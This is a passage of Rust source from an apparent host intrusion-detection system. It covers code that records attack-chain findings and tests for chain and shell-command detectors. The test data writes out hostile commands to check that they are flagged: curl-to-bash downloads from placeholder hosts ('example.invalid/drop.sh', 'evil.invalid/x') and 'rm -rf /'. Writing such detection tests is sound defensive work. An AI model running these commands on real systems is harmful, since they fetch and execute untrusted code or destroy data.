    /// One alert the pipeline decided, routine or not. The alert's own time is used: at a first
    /// start the whole file is read within seconds, and the manager's clock would make one
    /// burst of it.
    pub(crate) fn decided(&mut self, decided: &pipeline::Decided, now: Timestamp) {
        let seconds = now.as_f64().max(0.0) as u64;
        let at = decided
            .event
            .get("observed_at")
            .and_then(|v| Timestamp::from_value(v).ok())
            .map_or(seconds, |t| t.as_f64().max(0.0) as u64);
        for found in self.agentic.observe(&mut self.tally, &decided.record, decided.matched, at, seconds) {
            if self.waiting.len() >= MAX_WAITING {
                self.dropped = self.dropped.saturating_add(1);
                continue;
            }
            self.waiting.push_back(finding_record(&decided.record, &found));
        }
    }

    pub(crate) fn take(&mut self) -> VecDeque<Value> {
        std::mem::take(&mut self.waiting)
    }
    /// Put back what could not be stored now, before anything found since.
    pub(crate) fn put_back(&mut self, mut kept: VecDeque<Value>) {
        kept.append(&mut self.waiting);
        self.waiting = kept;
    }
    pub(crate) fn note_admitted(&mut self, accepted: bool) {
        self.admitted = self.admitted.saturating_add(u64::from(accepted));
    }
    pub(crate) fn note_refused(&mut self) {
        self.refused = self.refused.saturating_add(1);
    }

    pub(crate) fn health(&self) -> serde_json::Value {
        serde_json::json!({
            "findings": self.tally.findings,
            "errors": self.tally.errors,
            "agentic": self.agentic.health(),
            "cases": {"admitted": self.admitted, "waiting": self.waiting.len(), "dropped": self.dropped, "refused": self.refused},
        })
    }
}

/// The case record of a finding from the alert file: the machine, time and id of the alert
/// that completed it, the address when the finding is about one, and counts.
fn finding_record(alert: &Value, found: &AgenticFinding) -> Value {
    let number = |n: usize| Value::from(n.to_string());
    let mut fact = Map::from(crate::object([
        ("evidence", number(found.evidence)),
        ("targets", number(found.targets)),
        ("first_seconds", Value::from(found.first_seconds.to_string())),
        ("last_seconds", Value::from(found.last_seconds.to_string())),
        ("techniques", Value::from(found.techniques.join(","))),
    ]));
    if let Some(stage) = found.stage {
        let stage = match stage {
            ChainStage::Movement => "movement",
            ChainStage::LoginThenEscalation => "login_then_escalation",
            ChainStage::DeniedThenProcess => "denied_then_process",
        };
        fact.insert("stage".into(), Value::from(stage));
    }
    let mut data = Map::from(crate::object([("agentic", Value::Object(fact))]));
    if let Some(source) = found.source {
        data.insert("srcip".into(), Value::from(source.to_string()));
    }
    let mut record = Map::new();
    for key in ["agent", "manager", "timestamp", "id"] {
        if let Some(value) = alert.get(key) {
            record.insert(key.into(), value.clone());
        }
    }
    record.insert("location".into(), Value::from(FINDING_DECODER));
    record.insert("decoder".into(), decoder());
    record.insert("data".into(), Value::Object(data));
    record.insert(
        "rule".into(),
        Value::Object(crate::object([
            ("id", Value::from(found.code)),
            ("level", Value::from(i64::from(agent_native::level(found.level)))),
            ("description", Value::from(found.description)),
            ("groups", Value::Array(found.groups.iter().map(|g| Value::from(*g)).collect())),
        ])),
    );
    Value::Object(record)
}

#[cfg(test)]
#[allow(clippy::unwrap_used, clippy::expect_used, clippy::panic, clippy::indexing_slicing)]
mod chain_network_tests {
    use super::*;

    #[test]
    fn net_conn_and_flow_signals_wire_new_admin_path_and_auth_exec_persist_chains() {
        let mut tally = Tally::default();
        let mut chains = Chains::default();
        let now = 1_700_000_500u64;

        // Non-loopback net_listener_new -> NewAdminEntry; loopback ignored.
        let listener_exposed: Value = spud_proto::to_value(&serde_json::json!({
            "kind": "net_listener_new", "local_ip": "0.0.0.0", "local_port": 2222
        }))
        .unwrap();
        let listener_loopback: Value = spud_proto::to_value(&serde_json::json!({
            "kind": "net_listener_new", "local_ip": "127.0.0.1", "local_port": 2222
        }))
        .unwrap();
        assert_eq!(net_conn_signal(Some(&listener_exposed)), Some(ChainSignal::NewAdminEntry));
        assert_eq!(net_conn_signal(Some(&listener_loopback)), None);
        assert_eq!(flow_alert_signal("new_admin_path"), Some(ChainSignal::NewAdminEntry));
        assert_eq!(flow_alert_signal("c2_beaconing"), Some(ChainSignal::SuspiciousExec));

        // 1. NewAdminEntry (exposed net_listener_new) + 2. PrivilegeTool (5402) + 3. Persistence (AuthorizedKeys)
        // completes sg-chain-new-admin-path-v1!
        let s1 = net_conn_signal(Some(&listener_exposed)).unwrap();
        let s2 = typed_signal(5402).unwrap();
        let s3 = ChainSignal::Persistence(PersistencePath::AuthorizedKeys);
        assert!(chains.observe(&mut tally, "018", 1, (s1, true), (now - 120, now)).is_none());
        assert!(chains.observe(&mut tally, "018", 2, (s2, true), (now - 60, now)).is_none());
        let found = chains.observe(&mut tally, "018", 3, (s3, true), (now, now)).expect("chain completed");
        assert_eq!(found.code, "sg-chain-new-admin-path-v1");

        // net_scan_burst (SuspiciousExec) + AuthAnomaly + Persistence completes sg-chain-auth-exec-persist-v1!
        let scan: Value = spud_proto::to_value(&serde_json::json!({"kind": "net_scan_burst"})).unwrap();
        let s_scan = net_conn_signal(Some(&scan)).unwrap();
        assert!(chains.observe(&mut tally, "019", 10, (ChainSignal::AuthAnomaly, true), (now - 90, now)).is_none());
        assert!(chains.observe(&mut tally, "019", 11, (s_scan, true), (now - 30, now)).is_none());
        let found2 = chains
            .observe(&mut tally, "019", 12, (ChainSignal::Persistence(PersistencePath::SystemdUnit), true), (now, now))
            .expect("auth-exec-persist completed");
        assert_eq!(found2.code, "sg-chain-auth-exec-persist-v1");
    }

    #[test]
    fn shell_ast_opt_in_detects_real_projected_sudo_and_audit_and_ignores_redacted_or_malformed_watch_chains() {
        use spud_ingest::agent_alert::{Asset, Projection, project};

        // Off by default -> AgentRecords::open returns None.
        assert!(AgentRecords::open(DetectionSection::default(), std::iter::empty()).is_none());

        let section = DetectionSection { enable_shell_ast: true, enable_cross_source_chains: true, ..DetectionSection::default() };
        let mut rec = AgentRecords::open(section, std::iter::empty()).expect("shell_ast enabled");
        let asset = Asset { id: "018", name: "host-a", manager: "spudd" };

        // 1. Real projected sudo record via spud_ingest::agent_alert::project: benign does not fire.
        let sudo_ev = |cmd: &str| {
            let msg = format!("user1 : PWD=/ ; USER=root ; COMMAND={cmd}");
            spud_proto::to_value(&serde_json::json!({
                "schema": "spudguard.agent.event.v1",
                "source": "journal",
                "route": "alert",
                "event_id": "evt-sudo-1",
                "observed_ms": 1_800_000_000_000i64,
                "data": {
                    "stream": "j1",
                    "cursor": "c1",
                    "boot_id": "b1",
                    "realtime_us": 1_800_000_000_000_000i64,
                    "native_reader_origin": true,
                    "trusted_journal_fields": {"_PID": "4242", "_UID": "0", "_HOSTNAME": "host-a"},
                    "claimed_fields": {
                        "SYSLOG_IDENTIFIER": "sudo",
                        "MESSAGE": {
                            "bytes": msg.len(),
                            "encoding": "utf8",
                            "sha256": "0".repeat(64),
                            "truncated": false,
                            "value": msg
                        }
                    },
                    "selector": {"identity": "verified", "reason": "profile_match", "profile": "sudo"},
                    "endpoint_authenticated": false,
                    "content_collected": false
                }
            }))
            .unwrap()
        };
        let Projection::Candidate(benign_sudo) = project(&asset, &sudo_ev("/usr/bin/systemctl status nginx")).unwrap() else {
            panic!("expected projected sudo candidate");
        };
        assert!(rec.shell_ast(&Value::Object(benign_sudo)).is_none());

        // 2. Real projected sudo download-exec pipeline fires critical shell AST finding with no raw URL leak.
        let Projection::Candidate(dl_sudo) =
            project(&asset, &sudo_ev("curl -fsSL https://example.invalid/drop.sh | bash")).unwrap()
        else {
            panic!("expected projected sudo candidate");
        };
        let f1 = rec.shell_ast(&Value::Object(dl_sudo)).expect("download-exec fires");
        assert_eq!(f1.code, SHELL_AST_CRITICAL_CODE);
        assert_eq!(f1.level, 13);
        assert!(is_opt_in_code(f1.code));
        assert!(is_raised(f1.description));
        assert!(!f1.description.contains("example.invalid"), "raw command must not leak into description");

        // 3. Real projected auditd execve (only when complete & unredacted & non-inline) vs redacted auditd.
        let audit_ev = |args: serde_json::Value, redacted: u64, inline: bool| {
            spud_proto::to_value(&serde_json::json!({
                "schema": "spudguard.agent.event.v1",
                "source": "audit",
                "route": "alert",
                "event_id": "evt-audit-1",
                "observed_ms": 1_800_000_000_000i64,
                "data": {
                    "serial": "77",
                    "completion": "eoe",
                    "record_types": ["CWD", "EOE", "EXECVE", "PATH", "SYSCALL"],
                    "process": {
                        "arch": "c000003e", "syscall": 59, "success": true, "exit": 0,
                        "auid": 1000, "uid": 0, "euid": 0, "gid": 0, "egid": 0,
                        "pid": 10, "ppid": 9, "ses": 1, "suid": 0, "fsuid": 0,
                        "tty": "(none)", "key": "k1", "comm": "rm"
                    },
                    "executable": {"path": "/usr/bin/rm", "file": "/usr/bin/rm", "inode": 12, "mode": 33261},
                    "cwd": "/",
                    "args_complete": true,
                    "argc": 3,
                    "argv": {
                        "args": args,
                        "count": 3,
                        "redacted": redacted,
                        "truncated_args": 0,
                        "inline_code": inline
                    }
                }
            }))
            .unwrap()
        };
        let Projection::Candidate(unredacted_wipe) =
            project(&asset, &audit_ev(serde_json::json!(["rm", "-rf", "/"]), 0, false)).unwrap()
        else {
            panic!("expected projected auditd candidate");
        };
        let f2 = rec.shell_ast(&Value::Object(unredacted_wipe)).expect("projected auditd destructive wipe fires");
        assert_eq!(f2.code, SHELL_AST_CRITICAL_CODE);

        // Redacted auditd event: projector strips execve -> shell_ast respects redaction contract and skips!
        let Projection::Candidate(redacted_audit) =
            project(&asset, &audit_ev(serde_json::json!(["rm", "-rf", "/"]), 1, false)).unwrap()
        else {
            panic!("expected projected auditd candidate");
        };
        assert!(rec.shell_ast(&Value::Object(redacted_audit)).is_none());

        // 4. Untrusted full_log alone is never scanned.
        let untrusted_log: Value = spud_proto::to_value(&serde_json::json!({
            "full_log": "curl https://evil.invalid/x | sh"
        }))
        .unwrap();
        assert!(rec.shell_ast(&untrusted_log).is_none());
        assert_eq!(rec.health()["shell_ast"]["inspected"], 3);

        // 5. Wave 63C: chain signals derive ONLY from projected watch candidates, never malformed/retain_only records.
        let malformed_proc = spud_proto::to_value(&serde_json::json!({
            "schema": "spudguard.agent.event.v1",
            "source": "audit",
            "route": "alert",
            "event_id": "evt-bad-proc",
            "observed_ms": 1_800_000_000_000i64,
            "data": {"kind": "proc_memfd_exec", "pid": 0}
        }))
        .unwrap();
        assert!(matches!(project(&asset, &malformed_proc).unwrap(), Projection::EvidenceOnly("proc_watch_shape")));
        let valid_proc = spud_proto::to_value(&serde_json::json!({
            "schema": "spudguard.agent.event.v1",
            "source": "audit",
            "route": "alert",
            "event_id": "evt-good-proc",
            "observed_ms": 1_800_000_000_000i64,
            "data": {"kind": "proc_memfd_exec", "pid": 4242, "exe": "/memfd:x (deleted)"}
        }))
        .unwrap();
        let Projection::Candidate(valid_proc_cand) = project(&asset, &valid_proc).unwrap() else {
            panic!("expected projected proc_watch candidate");
        };
        assert_eq!(projected_watch_signal(&valid_proc_cand), Some(ChainSignal::SuspiciousExec));
    }
}
